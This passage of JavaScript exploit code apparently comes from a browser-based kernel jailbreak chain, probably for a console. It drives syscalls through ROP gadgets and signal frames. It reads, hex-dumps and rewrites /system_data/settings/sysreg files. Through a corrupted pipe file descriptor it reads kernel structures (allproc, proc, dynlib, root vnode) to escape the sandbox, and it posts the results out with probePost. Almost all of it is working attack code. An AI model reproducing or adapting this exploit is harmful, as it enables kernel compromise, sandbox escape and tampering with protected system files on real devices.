p12_frame(478, p12c2aFd, 0x9ff00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c2aFd, stage.backing + 0x10000, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(478, p12c2bFd, 0x9ff00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c2bFd, stage.backing + 0x10200, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cmpProbe('p12cmp2-9ff00', 0x9ff00);
}
p12_frame(6, p12c2aFd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(6, p12c2bFd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fsSetPath('/system_data/settings/sysreg.003');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sys3bFd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12sys3bFd, 0xc00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12sys3bFd, stage.backing + 0x10000, 0xc00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sys3bRd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12sys3bFd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sys3b-full', `fd=0x${hex32(p12sys3bFd)}|rd=0x${hex32(p12sys3bRd)}|k1=${k1Count}`);
for (let p12sys3I = 0; p12sys3I < Math.ceil(p12sys3bRd / 384); p12sys3I++) { const p12sys3N = Math.min(384, p12sys3bRd - p12sys3I * 384); probePost(`p12sys3b-${p12sys3I}`, `off=${0xc00 + p12sys3I * 384}|n=${p12sys3N}|hex=${p12bufHex2(0x10000 + p12sys3I * 384, p12sys3N)}|k1=${k1Count}`); }
}
if (false) {
const p12fnv = (off, n) => { let h = 0x811c9dc5; for (let p12i = 0; p12i < n; p12i++) { h ^= stage_view.getUint8(off + p12i); h = Math.imul(h, 0x01000193) >>> 0; } return h >>> 0; };
const p12eqBytes = (a, b, n) => { for (let p12i = 0; p12i < n; p12i++) if (stage_view.getUint8(a + p12i) !== stage_view.getUint8(b + p12i)) return 0; return 1; };
p12fsSetPath('/system_data/settings/sysreg.000');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rw0Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12rw0Fd, stage.backing + 0x10000, 0xc00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rw0Rd1 = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12rw0Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rw0H1 = p12fnv(0x10000, 0xc00);
p12fsSetPath('/system_data/settings/sysreg.000');
p12_frame(5, stage.backing + 0x13F00, 2, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rw0Fd2 = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12rw0Fd2, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(4, p12rw0Fd2, stage.backing + 0x10000, 0xc00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rw0Wr = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12rw0Fd2, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rw0Close2 = stage_view.getUint32(RESULT_OFF, true);
p12fsSetPath('/system_data/settings/sysreg.000');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rw0Fd3 = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12rw0Fd3, stage.backing + 0x12000, 0xc00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rw0Rd3 = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12rw0Fd3, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rw0H3 = p12fnv(0x12000, 0xc00);
const p12rw0Eq = p12eqBytes(0x10000, 0x12000, 0xc00);
probePost('p12rewrite-sys0', `fd1=0x${hex32(p12rw0Fd)}|rd1=0x${hex32(p12rw0Rd1)}|fd2=0x${hex32(p12rw0Fd2)}|wr=0x${hex32(p12rw0Wr)}|close2=0x${hex32(p12rw0Close2)}|fd3=0x${hex32(p12rw0Fd3)}|rd3=0x${hex32(p12rw0Rd3)}|h1=0x${p12rw0H1.toString(16)}|h3=0x${p12rw0H3.toString(16)}|eq=${p12rw0Eq}|k1=${k1Count}`);
}
if (false) {
const p12hash = (off, n) => { let h = 0x811c9dc5; for (let p12i = 0; p12i < n; p12i++) { h ^= stage_view.getUint8(off + p12i); h = Math.imul(h, 0x01000193) >>> 0; } return h >>> 0; };
p12fsSetPath('/system_data/settings/sysreg.000');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12b0Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12b0Fd, stage.backing + 0x10000, 0xc00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12b0Rd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12b0Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12base-sys0', `rd=0x${hex32(p12b0Rd)}|h=0x${p12hash(0x10000, 0xc00).toString(16)}|k1=${k1Count}`);
p12fsSetPath('/system_data/settings/sysreg.003');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12b3Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12b3Fd, stage.backing + 0x10000, 0x1800); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12b3Rd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12b3Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12base-sys3', `rd=0x${hex32(p12b3Rd)}|h=0x${p12hash(0x10000, 0x1800).toString(16)}|k1=${k1Count}`);
p12fsSetPath('/system_data/settings/sysreg.001');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12b1Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12b1Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12b1Fd, stage.backing + 0x10000, 0x3f00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12b1Rd0 = stage_view.getUint32(RESULT_OFF, true);
const p12b1H0 = p12hash(0x10000, 0x3f00);
p12_frame(478, p12b1Fd, 0x18000, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12b1Fd, stage.backing + 0x10000, 0x3f00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12b1Rd1 = stage_view.getUint32(RESULT_OFF, true);
const p12b1H1 = p12hash(0x10000, 0x3f00);
p12_frame(6, p12b1Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12base-sys1', `rd0=0x${hex32(p12b1Rd0)}|h0=0x${p12b1H0.toString(16)}|rd1=0x${hex32(p12b1Rd1)}|h18000=0x${p12b1H1.toString(16)}|k1=${k1Count}`);
p12fsSetPath('/system_data/settings/sysreg.002');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12b2Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12b2Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12b2Fd, stage.backing + 0x10000, 0x3f00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12b2Rd0 = stage_view.getUint32(RESULT_OFF, true);
const p12b2H0 = p12hash(0x10000, 0x3f00);
p12_frame(478, p12b2Fd, 0x50000, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12b2Fd, stage.backing + 0x10000, 0x3f00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12b2Rd1 = stage_view.getUint32(RESULT_OFF, true);
const p12b2H1 = p12hash(0x10000, 0x3f00);
p12_frame(478, p12b2Fd, 0x9c000, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12b2Fd, stage.backing + 0x10000, 0x3f00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12b2Rd2 = stage_view.getUint32(RESULT_OFF, true);
const p12b2H2 = p12hash(0x10000, 0x3f00);
p12_frame(6, p12b2Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12base-sys2', `rd0=0x${hex32(p12b2Rd0)}|h0=0x${p12b2H0.toString(16)}|rd50000=0x${hex32(p12b2Rd1)}|h50000=0x${p12b2H1.toString(16)}|rd9c000=0x${hex32(p12b2Rd2)}|h9c000=0x${p12b2H2.toString(16)}|k1=${k1Count}`);
}
if (false) {
const p12hash2 = (off, n) => { let h = 0x811c9dc5; for (let p12i = 0; p12i < n; p12i++) { h ^= stage_view.getUint8(off + p12i); h = Math.imul(h, 0x01000193) >>> 0; } return h >>> 0; };
const p12dumpHex = (label, n) => { const p12Chunks = Math.ceil(n / 800); for (let p12I = 0; p12I < p12Chunks; p12I++) { const p12N = Math.min(800, n - p12I * 800); probePost(`${label}-${p12I}`, `off=${p12I * 800}|n=${p12N}|hex=${p12bufHex2(0x10000 + p12I * 800, p12N)}|k1=${k1Count}`); } };
p12fsSetPath('/system_data/settings/sysreg.000');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12post0Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12post0Fd, stage.backing + 0x10000, 0xc00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12post0Rd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12post0Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12post-sys0', `fd=0x${hex32(p12post0Fd)}|rd=0x${hex32(p12post0Rd)}|h=0x${p12hash2(0x10000, 0xc00).toString(16)}|k1=${k1Count}`);
p12dumpHex('p12post0', 0xc00);
p12fsSetPath('/system_data/settings/sysreg.003');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12post3Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12post3Fd, stage.backing + 0x10000, 0x1800); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12post3Rd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12post3Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12post-sys3', `fd=0x${hex32(p12post3Fd)}|rd=0x${hex32(p12post3Rd)}|h=0x${p12hash2(0x10000, 0x1800).toString(16)}|k1=${k1Count}`);
p12dumpHex('p12post3', 0x1800);
}
if (false) {
const p12escRootVa = p12Allproc + 0x881670n;
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12escRootVa);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12escRootPtr = p12fdReadQ(p12rtOut);
probePost('p12esc-root', `va=0x${p12escRootVa.toString(16)}|ptr=0x${p12escRootPtr.toString(16)}|ok=${p12FdOk(p12escRootPtr) ? 1 : 0}|k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12fdProc + 0x3e8n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12escDynlib = p12fdReadQ(p12rtOut);
probePost('p12esc-proc', `proc=0x${p12fdProc.toString(16)}|dynlib=0x${p12escDynlib.toString(16)}|ok=${p12FdOk(p12escDynlib) ? 1 : 0}|k1=${k1Count}`);
let p12escLibRef = 0n, p12escScStart = 0n, p12escScEnd = 0n, p12escRestrict = 0;
if (p12FdOk(p12escDynlib)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12escDynlib);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc-dynlib-head', `q0=0x${p12fdReadQ(p12rtOut).toString(16)}|k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12escDynlib + 0x18n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12escLibRef = p12fdReadQ(p12rtOut);
probePost('p12esc-dynlib-ref', `libref=0x${p12escLibRef.toString(16)}|k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000001000000010n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12escDynlib + 0xf0n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x10); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12escScStart = p12fdReadQ(p12rtOut);
p12escScEnd = p12fdReadQ(p12rtOut + 8);
probePost('p12esc-dynlib-sc', `scStart=0x${p12escScStart.toString(16)}|scEnd=0x${p12escScEnd.toString(16)}|k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12escDynlib + 0x118n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12escRestrict = stage_view.getUint32(p12rtOut, true);
probePost('p12esc-dynlib-restrict', `restrict=0x${hex32(p12escRestrict)}|q=0x${p12fdReadQ(p12rtOut).toString(16)}|k1=${k1Count}`);
}
if (p12FdOk(p12escRootPtr)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000004000000040n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12escRootPtr);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc-rootdata', `q0=0x${p12fdReadQ(p12rtOut + 0x00).toString(16)}|q8=0x${p12fdReadQ(p12rtOut + 0x08).toString(16)}|q10=0x${p12fdReadQ(p12rtOut + 0x10).toString(16)}|q18=0x${p12fdReadQ(p12rtOut + 0x18).toString(16)}|q20=0x${p12fdReadQ(p12rtOut + 0x20).toString(16)}|q28=0x${p12fdReadQ(p12rtOut + 0x28).toString(16)}|q30=0x${p12fdReadQ(p12rtOut + 0x30).toString(16)}|q38=0x${p12fdReadQ(p12rtOut + 0x38).toString(16)}|k1=${k1Count}`);
}
}
let p12esc2RootPtr = 0n, p12esc2Dynlib = 0n;
let p12esc2WrSc = 0, p12esc2WrFd = 0, p12esc2Sc0 = 0n, p12esc2Sc1 = 0n, p12esc2Uid = 0xffffffff, p12esc2Isb = 0xffffffff;
const p12esc2RootVa = p12Allproc + 0x881670n;
